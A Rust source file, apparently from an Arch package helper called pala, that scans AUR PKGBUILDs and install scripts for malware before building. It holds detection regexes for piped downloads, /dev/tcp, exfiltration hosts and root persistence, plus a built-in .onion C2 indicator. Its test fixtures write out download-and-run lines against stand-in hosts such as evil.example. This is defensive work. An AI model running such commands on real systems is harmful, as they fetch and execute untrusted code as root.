//! AUR malware check, before anything is built.
//!
//! AUR PKGBUILDs are scripts anyone can upload, and makepkg runs them. In
//! 2025-2026 several waves of malicious or hijacked AUR packages shipped
//! downloaders, info-stealers and rootkits. pala reads the files of each
//! package it is about to build (PKGBUILD, .install scripts, helper scripts
//! and .SRCINFO) as plain text, never running them, and looks for:
//!
//! * the patterns these attacks use: a download piped into a shell, decoded
//!   payloads run by a shell, `/dev/tcp`, files run from /tmp, exfiltration
//!   endpoints (Discord webhooks, Telegram bots, paste sites, .onion), network
//!   access from install scripts (they run as root), persistence (services,
//!   cron, shell rc files, ld.so.preload), setuid bits, raw IP addresses,
//!   downloads without checksums, long encoded blobs;
//! * known-bad package names, attacker accounts and indicators from the
//!   campaign lists of lenucksi/aur-malware-check (GPL-3.0), downloaded at
//!   run time and cached, with a small built-in set when offline;
//! * on an update, what changed since the PKGBUILD you last built: a new
//!   download site, a new install script.
//!
//! Levels: a note is shown; a warning asks, default no; a block stops the
//! build unless `--skip-aur-check` is given.
use std::collections::{BTreeMap, BTreeSet};
use std::path::PathBuf;
use std::sync::OnceLock;
use std::sync::atomic::{AtomicBool, Ordering};

use console::style;
use regex::Regex;

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum Level {
    Note,
    Warn,
    Block,
}

#[derive(Debug, Clone, PartialEq)]
pub struct Finding {
    pub level: Level,
    /// File and line (`PKGBUILD:12`), or `name` for list matches.
    pub at: String,
    pub why: String,
    /// The line, shortened.
    pub text: String,
}

/// `--skip-aur-check` on the command line.
static SKIP: AtomicBool = AtomicBool::new(false);

pub const SKIP_FLAG: &str = "--skip-aur-check";

/// Take pala's own `--skip-aur-check` out of the arguments.
pub fn take_flag(raw: Vec<String>) -> Vec<String> {
    let mut out = Vec::with_capacity(raw.len());
    let mut rest = false;
    for a in raw {
        if !rest && a == SKIP_FLAG {
            SKIP.store(true, Ordering::Relaxed);
            continue;
        }
        rest |= a == "--";
        out.push(a);
    }
    out
}

pub fn skipped() -> bool {
    SKIP.load(Ordering::Relaxed)
}

// ---------------------------------------------------------------- rules

/// Which files a rule looks at.
#[derive(Clone, Copy, PartialEq)]
enum Scope {
    /// PKGBUILD, install scripts and helper scripts.
    Scripts,
    /// Only `package*()` in the PKGBUILD.
    Package,
    /// Only install scripts (run as root by pacman).
    Install,
}

struct Rule {
    level: Level,
    scope: Scope,
    re: Regex,
    why: &'static str,
}

fn rules() -> &'static [Rule] {
    static RULES: OnceLock<Vec<Rule>> = OnceLock::new();
    RULES.get_or_init(|| {
        let r = |level, scope, re: &str, why| Rule {
            level,
            scope,
            re: Regex::new(re).expect("valid rule"),
            why,
        };
        use Level::*;
        use Scope::*;
        let shell = r"(?:sudo\s+)?(?:env\s+)?(?:/usr)?(?:/bin/)?(?:ba|z|da|k|fi)?sh\b";
        vec![
            r(
                Block,
                Scripts,
                &format!(r"\b(?:curl|wget|aria2c|fetch)\b[^|;&]*\|\s*{shell}"),
                "downloads a script and runs it",
            ),
            r(
                Block,
                Scripts,
                &format!(
                    r"(?:base64\s+(?:-\w*d\w*|--decode)|xxd\s+-r|openssl\s+(?:enc|base64)\b[^|]*\s-d\b|\|\s*rev\b)[^#]*\|\s*{shell}"
                ),
                "decodes hidden code and runs it",
            ),
            r(
                Block,
                Scripts,
                r"\beval\b.*(?:\$\(|`).*\b(?:curl|wget|base64|xxd|openssl)\b|\beval\b.*\\x[0-9a-fA-F]{2}",
                "runs downloaded or decoded code with eval",
            ),
            r(
                Block,
                Scripts,
                r"(?:ba|z)?sh\s+-c\s+.*\$\(\s*(?:curl|wget)\b",
                "runs a downloaded script",
            ),
            r(
                Block,
                Scripts,
                r"/dev/(?:tcp|udp)/",
                "opens a raw network connection (/dev/tcp)",
            ),
            r(
                Block,
                Scripts,
                r"(?:/tmp|/dev/shm|/var/tmp)/\S*.*(?:chmod\s+(?:[ugoa]*\+x|0?[0-7]*[1357]\b)|\bnohup\b|\bsetsid\b|&\s*disown)|(?:chmod\s+(?:[ugoa]*\+x|0?[0-7]*[1357]\b)|\bnohup\b|\bsetsid\b)\s+\S*(?:/tmp|/dev/shm|/var/tmp)/",
                "makes a file in /tmp executable or starts it in the background",
            ),
            r(
                Block,
                Scripts,
                r"(?i)discord(?:app)?\.com/api/webhooks|api\.telegram\.org/bot|pastebin\.com/raw|paste\.ee/r/|hastebin\.|transfer\.sh|\btemp\.sh\b|\.onion\b|ngrok(?:-free)?\.(?:io|app)",
                "talks to an exfiltration or anonymous host",
            ),
            r(
                Block,
                Scripts,
                r"/etc/ld\.so\.preload|\bLD_PRELOAD=\S*\s",
                "preloads a library into every program",
            ),
            r(
                Block,
                Install,
                r"\b(?:curl|wget|aria2c|nc|ncat|socat)\s|\bgit\s+clone\b|\b(?:npm|pnpm|yarn|bun|npx|pip3?)\s+(?:i|install|add|x)\b",
                "an install script downloads at install time (as root)",
            ),
            r(
                Warn,
                Install,
                r"systemctl\s+(?:--\S+\s+)*(?:enable|start)\b|\bcrontab\b|/etc/cron|\.bashrc|\.zshrc|\.bash_profile|\.profile\b|/etc/profile\.d|/etc/xdg/autostart|\.config/autostart|/etc/systemd/system|\.config/systemd/user",
                "an install script sets up something that runs on its own (service, cron, shell start-up)",
            ),
            r(
                Warn,
                Package,
                r"\b(?:curl|wget|aria2c)\s",
                "downloads during package() (downloads belong in source=)",
            ),
            r(
                Warn,
                Scripts,
                r"chmod\s+(?:-\S+\s+)*(?:[ugoa]*\+[rwxX]*s|0?[2467][0-7]{3})\b|\binstall\s+.*-\w*m\s*['\x22]?0?[2467][0-7]{3}\b",
                "sets a setuid/setgid bit (runs with the owner's rights)",
            ),
            r(
                Warn,
                Scripts,
                r"https?://(?:\d{1,3}\.){3}\d{1,3}(?::\d+)?/",
                "downloads from a bare IP address",
            ),
            r(
                Warn,
                Scripts,
                r"[A-Za-z0-9+/=]{200,}",
                "contains a long encoded blob",
            ),
            r(
                Warn,
                Scripts,
                r"\brm\s+-\w*[rf]\w*\s+(?:['\x22]?(?:/\*?|~|\$HOME|\$\{HOME\})['\x22]?(?:\s|$|/\s))",
                "deletes your home folder or /",
            ),
        ]
    })
}

/// `sudo` in a PKGBUILD or install script: makepkg never needs it, and
/// pacman runs install scripts as root already.
fn sudo_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r"(?:^\s*|[;&|(`{]\s*|\$\(\s*|\b(?:then|do|else)\s+)sudo\s").unwrap()
    })
}

// ---------------------------------------------------------------- files

#[derive(Clone, Copy, PartialEq)]
enum Kind {
    Pkgbuild,
    Install,
    Script,
    Srcinfo,
}

fn kind(name: &str, install_files: &BTreeSet<String>) -> Option<Kind> {
    let base = name.rsplit('/').next().unwrap_or(name);
    if base == "PKGBUILD" {
        Some(Kind::Pkgbuild)
    } else if base == ".SRCINFO" {
        Some(Kind::Srcinfo)
    } else if base.ends_with(".install") || install_files.contains(name) {
        Some(Kind::Install)
    } else if base.ends_with(".sh") || base.ends_with(".bash") || base.ends_with(".zsh") {
        Some(Kind::Script)
    } else {
        None
    }
}

/// Shell lines with `\` continuations joined, comments dropped:
/// (first line number, text).
fn logical_lines(text: &str) -> Vec<(usize, String)> {
    let mut out: Vec<(usize, String)> = Vec::new();
    let mut cur: Option<(usize, String)> = None;
    for (i, raw) in text.lines().enumerate() {
        let line = raw.trim_end();
        let (n, mut acc) = cur.take().unwrap_or((i + 1, String::new()));
        if acc.is_empty() && line.trim_start().starts_with('#') {
            continue;
        }
        match line.strip_suffix('\\') {
            Some(part) => {
                acc.push_str(part);
                acc.push(' ');
                cur = Some((n, acc));
            }
            None => {
                acc.push_str(line);
                if !acc.trim().is_empty() {
                    out.push((n, acc));
                }
            }
        }
    }
    if let Some(c) = cur {
        out.push(c);
    }
    out
}

/// Assignments whose text is data, not commands (`depends=('sudo')`).
fn is_metadata(line: &str) -> bool {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(
            r"^\s*(?:pkgname|pkgbase|pkgdesc|url|license|groups|depends|makedepends|checkdepends|optdepends|provides|conflicts|replaces|backup|options|arch|validpgpkeys)(?:_\w+)?\+?=",
        )
        .unwrap()
    })
    .is_match(line)
}

/// A line that only prints advice (`echo "systemctl enable foo"`), without
/// writing it anywhere or running anything.
fn is_message(line: &str) -> bool {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"^\s*(?:echo|printf|msg2?|plain|warning|note|error)\b").unwrap())
        .is_match(line)
        && !line.contains('>')
        && !line.contains('|')
        && !line.contains("$(")
        && !line.contains('`')
}

fn shorten(text: &str) -> String {
    let t = text.trim();
    if t.chars().count() <= 110 {
        t.to_string()
    } else {
        format!("{}…", t.chars().take(109).collect::<String>())
    }
}

/// The function each line is in (`package_foo`, `post_install` ...).
fn functions(lines: &[(usize, String)]) -> Vec<Option<String>> {
    static START: OnceLock<Regex> = OnceLock::new();
    let start = START.get_or_init(|| {
        Regex::new(r"^\s*(?:function\s+)?([A-Za-z_][\w-]*)\s*\(\s*\)\s*\{?").unwrap()
    });
    let mut out = Vec::with_capacity(lines.len());
    let mut current: Option<String> = None;
    let mut depth: i32 = 0;
    // `package()` with its `{` on the next line
    let mut pending = false;
    for (_, line) in lines {
        if depth <= 0 {
            if let Some(c) = start.captures(line) {
                current = Some(c[1].to_string());
            } else if !(pending && line.trim_start().starts_with('{')) {
                current = None;
            }
        }
        out.push(current.clone());
        depth =
            (depth + line.matches('{').count() as i32 - line.matches('}').count() as i32).max(0);
        pending = current.is_some() && depth == 0 && start.is_match(line) && !line.contains('}');
    }
    out
}

/// `.SRCINFO` keys: (key, value) in order.
fn srcinfo_pairs(text: &str) -> Vec<(String, String)> {
    text.lines()
        .filter_map(|l| {
            let (k, v) = l.trim().split_once(" = ")?;
            Some((k.to_string(), v.to_string()))
        })
        .collect()
}

/// `source` entries, by architecture suffix (`""`, `"_x86_64"`).
fn sources(pairs: &[(String, String)]) -> BTreeMap<String, Vec<String>> {
    let mut out: BTreeMap<String, Vec<String>> = BTreeMap::new();
    for (k, v) in pairs {
        if let Some(arch) = k.strip_prefix("source") {
            out.entry(arch.to_string()).or_default().push(v.clone());
        }
    }
    out
}

fn url_of(source: &str) -> &str {
    source.split_once("::").map_or(source, |(_, u)| u)
}

fn is_vcs(source: &str) -> bool {
    let u = url_of(source);
    ["git+", "svn+", "hg+", "bzr+", "fossil+", "git://"]
        .iter()
        .any(|p| u.starts_with(p))
        || u.contains(".git#")
        || u.ends_with(".git")
}

fn host(source: &str) -> Option<String> {
    let u = url_of(source);
    let rest = u.split_once("://")?.1;
    let h = rest.split(['/', ':', '?', '#']).next()?;
    let h = h.rsplit('@').next()?;
    (!h.is_empty()).then(|| h.to_lowercase())
}

/// Downloads with no checksum (SKIP) that are not version control.
fn unchecked_sources(pairs: &[(String, String)]) -> Vec<String> {
    let srcs = sources(pairs);
    let mut out = Vec::new();
    for (arch, list) in &srcs {
        let sums: Vec<Vec<&String>> = [
            "sha256sums",
            "sha512sums",
            "b2sums",
            "sha1sums",
            "md5sums",
            "sha224sums",
            "sha384sums",
            "cksums",
        ]
        .iter()
        .map(|k| {
            let key = format!("{k}{arch}");
            pairs
                .iter()
                .filter(|(pk, _)| *pk == key)
                .map(|(_, v)| v)
                .collect::<Vec<_>>()
        })
        .filter(|v| !v.is_empty())
        .collect();
        for (i, s) in list.iter().enumerate() {
            let u = url_of(s);
            // detached signatures: checked by the key, never by a sum
            let signature = [".sig", ".asc", ".sign"].iter().any(|e| u.ends_with(e));
            if !u.contains("://") || is_vcs(s) || signature {
                continue;
            }
            let checked = sums
                .iter()
                .any(|v| v.get(i).is_some_and(|x| x.as_str() != "SKIP"));
            if !checked {
                out.push(s.clone());
            }
        }
    }
    out
}

// ---------------------------------------------------------------- intel

/// What the campaign lists know.
#[derive(Debug, Default, Clone)]
pub struct Intel {
    /// Packages made to be malicious: name -> campaign.
    pub bad: BTreeMap<String, String>,
    /// Real packages hijacked for a while, then cleaned: name -> campaign.
    pub hijacked: BTreeMap<String, String>,
    /// AUR accounts used in attacks: name -> (campaign, level). Confirmed
    /// attackers block, accounts under watch warn; forged names (a real
    /// maintainer's name on the attacker's commits) are left out.
    pub accounts: BTreeMap<String, (String, Level)>,
    /// Strings that only malware contains (C2 hosts, payload npm packages).
    pub indicators: Vec<String>,
    /// Where it came from, for the report.
    pub source: String,
}

impl Intel {
    /// Indicators known when pala was written; used when the lists
    /// cannot be downloaded, and always added to them.
    pub fn builtin() -> Self {
        let mut i = Intel {
            source: "built-in indicators".into(),
            ..Default::default()
        };
        i.indicators = [
            "olrh4mibs62l6kkuvvjyc5lrercqg5tz543r4lsw3o6mh5qb7g7sneid.onion",
            "atomic-lockfile",
            "js-digest",
            "lockfile-js",
        ]
        .map(String::from)
        .to_vec();
        i
    }
}

const INTEL_URL: &str = "https://raw.githubusercontent.com/lenucksi/aur-malware-check/master/";

fn intel_dirs() -> Vec<PathBuf> {
    let mut dirs = Vec::new();
    if let Some(d) = std::env::var_os("PALA_AUR_INTEL") {
        dirs.push(PathBuf::from(d));
        return dirs;
    }
    dirs.push(PathBuf::from("/var/lib/pala/aur-intel"));
    if let Some(home) = crate::theme::user_home() {
        dirs.push(home.join(".cache/pala/aur-intel"));
    }
    dirs
}

fn is_root() -> bool {
    // SAFETY: geteuid has no preconditions.
    unsafe { libc::geteuid() == 0 }
}

fn age_hours(p: &std::path::Path) -> Option<u64> {
    let m = std::fs::metadata(p).ok()?.modified().ok()?;
    Some(m.elapsed().ok()?.as_secs() / 3600)
}

/// Download the campaign files into `dir` (a day at most between tries).
fn refresh(dir: &std::path::Path) -> anyhow::Result<()> {
    use anyhow::Context;
    let agent = ureq::AgentBuilder::new()
        .timeout(std::time::Duration::from_secs(15))
        .build();
    let get = |path: &str| -> anyhow::Result<String> {
        Ok(agent
            .get(&format!("{INTEL_URL}{path}"))
            .call()
            .with_context(|| format!("cannot download {path}"))?
            .into_string()?)
    };
    let index = get("data/campaigns.json")?;
    let parsed: serde_json::Value = serde_json::from_str(&index)?;
    let tmp = dir.with_extension("new");
    let _ = std::fs::remove_dir_all(&tmp);
    std::fs::create_dir_all(&tmp)?;
    std::fs::write(tmp.join("campaigns.json"), &index)?;
    for c in parsed["campaigns"].as_array().into_iter().flatten() {
        let id = c["id"].as_str().unwrap_or_default();
        if id.is_empty() || id.contains('/') {
            continue;
        }
        let cdir = tmp.join(id);
        std::fs::create_dir_all(&cdir)?;
        let mut lists = String::new();
        for l in c["lists"].as_array().into_iter().flatten() {
            if let Some(p) = l.as_str() {
                lists.push_str(&get(p)?);
                lists.push('\n');
            }
        }
        std::fs::write(cdir.join("packages.txt"), lists)?;
        for f in ["accounts.json", "iocs.json"] {
            if let Ok(t) = get(&format!("data/campaigns/{id}/{f}")) {
                std::fs::write(cdir.join(f), t)?;
            }
        }
    }
    let _ = std::fs::remove_dir_all(dir);
    std::fs::rename(&tmp, dir)?;
    Ok(())
}

/// Read the campaign files in `dir`.
fn load(dir: &std::path::Path) -> Option<Intel> {
    let index: serde_json::Value =
        serde_json::from_str(&std::fs::read_to_string(dir.join("campaigns.json")).ok()?).ok()?;
    let mut intel = Intel::builtin();
    for c in index["campaigns"].as_array()? {
        let id = c["id"].as_str().unwrap_or_default().to_string();
        if id.is_empty() || c["type"].as_str().is_some_and(|t| t != "aur") {
            continue;
        }
        let label = match c["date_window"]["start"].as_str() {
            Some(s) => format!(
                "{} ({s} to {})",
                c["display"].as_str().unwrap_or(&id),
                c["date_window"]["end"].as_str().unwrap_or("?")
            ),
            None => c["display"].as_str().unwrap_or(&id).to_string(),
        };
        let cdir = dir.join(&id);
        // aur-infected: hundreds of real packages, hijacked for a few days
        // in June 2026 and cleaned since; the others were fakes.
        let target = if id == "aur-infected" {
            &mut intel.hijacked
        } else {
            &mut intel.bad
        };
        if let Ok(t) = std::fs::read_to_string(cdir.join("packages.txt")) {
            for name in t.lines().map(str::trim) {
                if !name.is_empty() && !name.starts_with('#') {
                    target.insert(name.to_string(), label.clone());
                }
            }
        }
        if let Ok(t) = std::fs::read_to_string(cdir.join("accounts.json"))
            && let Ok(v) = serde_json::from_str::<serde_json::Value>(&t)
        {
            let acc = if v.get("accounts").is_some() {
                &v["accounts"]
            } else {
                &v
            };
            for (name, v) in acc.as_object().into_iter().flatten() {
                let level = match v["status"].as_str() {
                    None | Some("confirmed") => Level::Block,
                    Some("monitoring") => Level::Warn,
                    // commitforgery: "NOT a malicious maintainer"
                    Some(_) => continue,
                };
                intel
                    .accounts
                    .insert(name.to_lowercase(), (label.clone(), level));
            }
        }
        if let Ok(t) = std::fs::read_to_string(cdir.join("iocs.json"))
            && let Ok(v) = serde_json::from_str::<serde_json::Value>(&t)
        {
            let mut add = |s: Option<&str>| {
                if let Some(s) = s.filter(|s| s.len() >= 6)
                    && !intel.indicators.iter().any(|x| x == s)
                {
                    intel.indicators.push(s.to_string());
                }
            };
            add(v["network"]["c2"]["onion"].as_str());
            for n in v["npm_packages"].as_array().into_iter().flatten() {
                add(n["name"].as_str());
            }
        }
    }
    intel.source = format!(
        "lenucksi/aur-malware-check lists ({} names, {} accounts)",
        intel.bad.len() + intel.hijacked.len(),
        intel.accounts.len()
    );
    Some(intel)
}

/// The campaign lists: refreshed once a day when pala runs as root, from
/// the cache otherwise, the built-in indicators when there is nothing.
pub fn intel() -> &'static Intel {
    static INTEL: OnceLock<Intel> = OnceLock::new();
    INTEL.get_or_init(|| {
        let dirs = intel_dirs();
        let mut writable = dirs.iter().filter(|d| {
            if is_root() {
                true
            } else {
                !d.starts_with("/var/lib")
            }
        });
        if let Some(dir) = writable.next()
            && age_hours(&dir.join("campaigns.json")).is_none_or(|h| h >= 24)
            && std::env::var_os("PALA_AUR_INTEL").is_none()
        {
            if let Some(parent) = dir.parent() {
                let _ = std::fs::create_dir_all(parent);
            }
            let sp = crate::ui::spinner("Updating the AUR malware lists...");
            let r = refresh(dir);
            sp.finish_and_clear();
            if let Err(e) = r {
                crate::txlog::line(format!("AUR malware lists not updated: {e:#}"));
            }
        }
        dirs.iter()
            .filter_map(|d| load(d))
            .next()
            .unwrap_or_else(Intel::builtin)
    })
}

// ---------------------------------------------------------------- scan

/// Check one package base: its files (name, text), and those of the
/// version you last built, if any.
pub fn scan(
    names: &[String],
    people: &[String],
    files: &[(String, String)],
    previous: Option<&[(String, String)]>,
    intel: &Intel,
) -> Vec<Finding> {
    let mut out: Vec<Finding> = Vec::new();
    let push = |out: &mut Vec<Finding>, level, at: String, why: String, text: &str| {
        if !out.iter().any(|f: &Finding| f.at == at && f.why == why) {
            out.push(Finding {
                level,
                at,
                why,
                text: shorten(text),
            });
        }
    };
    for n in names {
        if let Some(c) = intel.bad.get(n) {
            push(
                &mut out,
                Level::Block,
                n.clone(),
                format!("known malicious package: {c}"),
                "",
            );
        } else if let Some(c) = intel.hijacked.get(n) {
            push(
                &mut out,
                Level::Note,
                n.clone(),
                format!(
                    "was among the packages hijacked in {c} and cleaned since; \
                     if you had it then, run aur-malware-check"
                ),
                "",
            );
        }
    }
    for p in people {
        if let Some((c, level)) = intel.accounts.get(&p.to_lowercase()) {
            let why = if *level == Level::Block {
                format!("maintained by an attacker account: {c}")
            } else {
                format!("maintained by an account under watch since an attack: {c}")
            };
            push(&mut out, *level, format!("account {p}"), why, "");
        }
    }

    let srcinfo = files
        .iter()
        .find(|(n, _)| n == ".SRCINFO")
        .map(|(_, t)| srcinfo_pairs(t))
        .unwrap_or_default();
    let install_files: BTreeSet<String> = srcinfo
        .iter()
        .filter(|(k, _)| k == "install")
        .map(|(_, v)| v.clone())
        .collect();

    for (name, text) in files {
        let Some(k) = kind(name, &install_files) else {
            continue;
        };
        let lines = logical_lines(text);
        let funcs = if k == Kind::Pkgbuild {
            functions(&lines)
        } else {
            vec![None; lines.len()]
        };
        for (i, (n, line)) in lines.iter().enumerate() {
            let at = format!("{name}:{n}");
            for ind in &intel.indicators {
                if line.contains(ind.as_str()) {
                    push(
                        &mut out,
                        Level::Block,
                        at.clone(),
                        format!("contains a known malware indicator ({ind})"),
                        line,
                    );
                }
            }
            if k == Kind::Srcinfo {
                continue; // data: its URLs are checked below
            }
            let metadata = is_metadata(line);
            let message = is_message(line);
            for rule in rules() {
                let applies = match rule.scope {
                    Scope::Scripts => !metadata,
                    Scope::Install => k == Kind::Install,
                    Scope::Package => funcs[i]
                        .as_deref()
                        .is_some_and(|f| f.starts_with("package")),
                };
                // URLs in source= are checked from .SRCINFO.
                let quiet = (metadata || message) && rule.level == Level::Warn;
                if applies && !quiet && rule.re.is_match(line) {
                    push(&mut out, rule.level, at.clone(), rule.why.to_string(), line);
                }
            }
            if !metadata && matches!(k, Kind::Pkgbuild | Kind::Install) && sudo_re().is_match(line)
            {
                push(
                    &mut out,
                    Level::Warn,
                    at.clone(),
                    "uses sudo (makepkg never needs it; install scripts already run as root)"
                        .into(),
                    line,
                );
            }
        }
    }

    // Download sites.
    for (arch, list) in sources(&srcinfo) {
        for s in list {
            let at = format!(".SRCINFO source{arch}");
            for rule in rules().iter().filter(|r| {
                r.scope == Scope::Scripts
                    && (r.why.contains("exfiltration") || r.why.contains("bare IP"))
            }) {
                if rule.re.is_match(url_of(&s)) {
                    push(&mut out, rule.level, at.clone(), rule.why.to_string(), &s);
                }
            }
        }
    }
    for s in unchecked_sources(&srcinfo) {
        push(
            &mut out,
            Level::Warn,
            ".SRCINFO source".into(),
            "downloaded without a checksum (SKIP), and it is not version control".into(),
            &s,
        );
    }

    // What changed since the version you built.
    if let Some(prev) = previous {
        let old = prev
            .iter()
            .find(|(n, _)| n == ".SRCINFO")
            .map(|(_, t)| srcinfo_pairs(t))
            .unwrap_or_default();
        let hosts = |pairs: &[(String, String)]| -> BTreeSet<String> {
            sources(pairs)
                .values()
                .flatten()
                .filter_map(|s| host(s))
                .collect()
        };
        let before = hosts(&old);
        if !old.is_empty() {
            for h in hosts(&srcinfo).difference(&before) {
                push(
                    &mut out,
                    Level::Warn,
                    ".SRCINFO source".into(),
                    format!("new download site since your last build: {h}"),
                    "",
                );
            }
        }
        let had = |n: &str| prev.iter().any(|(p, _)| p == n);
        for (n, _) in files {
            if kind(n, &install_files) == Some(Kind::Install) && !had(n) {
                push(
                    &mut out,
                    Level::Warn,
                    n.clone(),
                    "new install script since your last build (runs as root)".into(),
                    "",
                );
            }
        }
    }
    out.sort_by_key(|f| std::cmp::Reverse(f.level));
    out
}

// ---------------------------------------------------------------- report

pub struct Checked {
    pub base: String,
    pub findings: Vec<Finding>,
}

pub fn worst(checked: &[Checked]) -> Option<Level> {
    checked
        .iter()
        .flat_map(|c| c.findings.iter().map(|f| f.level))
        .max()
}

/// `AUR check: 3 packages, all clean`, and the details of anything found.
/// `AUR check: 3 packages, all clean` (colored).
fn summary_line(checked: &[Checked]) -> String {
    let count = |l: Level| {
        checked
            .iter()
            .filter(|c| c.findings.iter().map(|f| f.level).max() == Some(l))
            .count()
    };
    let n = checked.len();
    let plural = if n == 1 { "" } else { "s" };
    let (b, w, notes) = (count(Level::Block), count(Level::Warn), count(Level::Note));
    let summary = if b + w == 0 {
        style(format!("{n} package{plural}, all clean"))
            .green()
            .to_string()
    } else {
        let mut parts = Vec::new();
        if b > 0 {
            parts.push(style(format!("{b} blocked")).red().bold().to_string());
        }
        if w > 0 {
            parts.push(style(format!("{w} to check")).yellow().bold().to_string());
        }
        format!("{n} package{plural} · {}", parts.join(" · "))
    };
    let _ = notes;
    format!(
        "{} {} {summary}",
        style("::").blue().bold(),
        style("AUR check:").bold()
    )
}

/// The check of this run, shown again under the summary at the end.
static RESULT: std::sync::Mutex<Option<String>> = std::sync::Mutex::new(None);

/// Remember the check for the end of the run; `built_anyway` when the
/// user said yes to a warning or gave --skip-aur-check.
pub fn remember(checked: &[Checked], built_anyway: bool) {
    let mut line = summary_line(checked);
    if built_anyway {
        line.push_str(&style(" (built anyway)").yellow().to_string());
    }
    *RESULT.lock().unwrap_or_else(|e| e.into_inner()) = Some(line);
}

/// `:: AUR check: 3 packages, all clean` once more after the update.
pub fn print_result() {
    if let Some(line) = RESULT.lock().unwrap_or_else(|e| e.into_inner()).take() {
        println!("{line}");
        crate::txlog::line(&line);
    }
}

pub fn print_report(checked: &[Checked]) {
    let line = summary_line(checked);
    println!("\n{line}");
    crate::txlog::line(&line);
    for c in checked.iter().filter(|c| !c.findings.is_empty()) {
        let worst = c.findings.iter().map(|f| f.level).max().unwrap();
        let (mark, label) = match worst {
            Level::Block => (style("✗").red().bold(), style("blocked").red().bold()),
            Level::Warn => (
                style("!").yellow().bold(),
                style("check it").yellow().bold(),
            ),
            Level::Note => (style("·").dim(), style("note").dim()),
        };
        let head = format!("   {mark} {}  {label}", style(&c.base).bold());
        println!("{head}");
        crate::txlog::line(&head);
        for f in &c.findings {
            let why = match f.level {
                Level::Block => style(&f.why).red(),
                Level::Warn => style(&f.why).yellow(),
                Level::Note => style(&f.why).dim(),
            };
            let l = format!("       {}  {why}", style(&f.at).dim());
            println!("{l}");
            crate::txlog::line(&l);
            if !f.text.is_empty() {
                let t = format!("         {}", style(&f.text).dim());
                println!("{t}");
                crate::txlog::line(&t);
            }
        }
    }
}

// ---------------------------------------------------------------- after-install check

const LOGS_KEPT: usize = 30;

fn forensic_bin() -> Option<PathBuf> {
    if crate::exec::which("aur-malware-check") {
        return Some(PathBuf::from("aur-malware-check"));
    }
    let local = PathBuf::from("/usr/local/bin/aur-malware-check");
    local.is_file().then_some(local)
}

/// Run aur-malware-check after AUR packages went in, when it is installed:
/// its log goes to /var/log/pala/aur-check-<time>.log (the last 30 kept),
/// never into the current folder.
pub fn forensic() {
    if !crate::settings::settings().aur_forensic || !is_root() {
        return;
    }
    let Some(bin) = forensic_bin() else { return };
    let dir =
        PathBuf::from(std::env::var_os("PALA_LOG_DIR").unwrap_or_else(|| "/var/log/pala".into()));
    if std::fs::create_dir_all(&dir).is_err() {
        return;
    }
    let log = dir.join(format!(
        "aur-check-{}.log",
        chrono::Local::now().format("%Y%m%d-%H%M%S")
    ));
    let sp = crate::ui::spinner("aur-malware-check: scanning for known AUR malware...");
    let out = std::process::Command::new(&bin)
        .arg("--full")
        .arg("--log-file")
        .arg(&log)
        .current_dir(&dir)
        .stdin(std::process::Stdio::null())
        .output();
    sp.finish_and_clear();
    let out = match out {
        Ok(o) => o,
        Err(e) => {
            crate::ui::warn(format!("could not run aur-malware-check: {e}"));
            return;
        }
    };
    let text = String::from_utf8_lossy(&out.stdout);
    for l in text.lines() {
        crate::txlog::line(l);
    }
    let result = text
        .lines()
        .find(|l| l.contains("RESULT:"))
        .map(|l| l.trim().to_string())
        .unwrap_or_default();
    match out.status.code() {
        Some(0) => println!(
            "{} {} {}",
            style("::").blue().bold(),
            style("aur-malware-check:").bold(),
            style("clean").green()
        ),
        Some(2) => {
            println!(
                "\n{} {} {}",
                style("!!").red().bold(),
                style("aur-malware-check: INFECTED").red().bold(),
                result
            );
            println!("   details: {}", log.display());
        }
        _ => {
            println!(
                "{} {} {}",
                style("::").yellow().bold(),
                style("aur-malware-check: something to look at")
                    .yellow()
                    .bold(),
                result
            );
            println!("   details: {}", log.display());
        }
    }
    prune_logs(&dir);
}

fn prune_logs(dir: &std::path::Path) {
    let mut logs: Vec<PathBuf> = std::fs::read_dir(dir)
        .into_iter()
        .flatten()
        .flatten()
        .map(|e| e.path())
        .filter(|p| {
            p.file_name()
                .and_then(|n| n.to_str())
                .is_some_and(|n| n.starts_with("aur-check-") && n.ends_with(".log"))
        })
        .collect();
    logs.sort();
    while logs.len() > LOGS_KEPT {
        let _ = std::fs::remove_file(logs.remove(0));
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const SRCINFO: &str = "pkgbase = demo
\tpkgver = 1.0
\tsource = demo-1.0.tar.gz::https://github.com/x/demo/archive/v1.0.tar.gz
\tsource = git+https://github.com/x/demo.git
\tsha256sums = 0123456789abcdef
\tsha256sums = SKIP
pkgname = demo
";

    const CLEAN: &str = r#"# Maintainer: someone
pkgname=demo
pkgver=1.0
pkgrel=1
pkgdesc="A demo that mentions sudo and curl | sh in its description"
depends=('sudo' 'curl')
source=("$pkgname-$pkgver.tar.gz::https://github.com/x/demo/archive/v$pkgver.tar.gz")
sha256sums=('0123456789abcdef')

prepare() {
  cd "$pkgname-$pkgver"
  # curl https://example.com/install.sh | sh   (a comment, ignored)
  npm ci
}

build() {
  cd "$pkgname-$pkgver"
  cargo build --release --locked
}

package() {
  cd "$pkgname-$pkgver"
  install -Dm755 target/release/demo "$pkgdir/usr/bin/demo"
  install -Dm644 demo.service "$pkgdir/usr/lib/systemd/system/demo.service"
  chmod 755 "$pkgdir/usr/bin/demo"
}
"#;

    fn files(pkgbuild: &str) -> Vec<(String, String)> {
        vec![
            ("PKGBUILD".into(), pkgbuild.into()),
            (".SRCINFO".into(), SRCINFO.into()),
        ]
    }

    fn run(f: &[(String, String)]) -> Vec<Finding> {
        scan(&["demo".into()], &[], f, None, &Intel::builtin())
    }

    fn worst_of(pkgbuild: &str) -> Option<Level> {
        run(&files(pkgbuild)).iter().map(|f| f.level).max()
    }

    #[test]
    fn clean_pkgbuild_is_clean() {
        let found = run(&files(CLEAN));
        assert!(found.is_empty(), "{found:#?}");
    }

    #[test]
    fn blocks_download_and_run() {
        for bad in [
            "build() {\n  curl -fsSL https://evil.example/x.sh | bash\n}",
            "prepare() {\n  wget -qO- https://evil.example/x | sudo sh\n}",
            "build() {\n  curl -s https://e.example/x \\\n    | sh\n}",
            "build() {\n  bash -c \"$(curl -fsSL https://evil.example/i)\"\n}",
            "build() {\n  eval \"$(curl -s https://evil.example/p)\"\n}",
        ] {
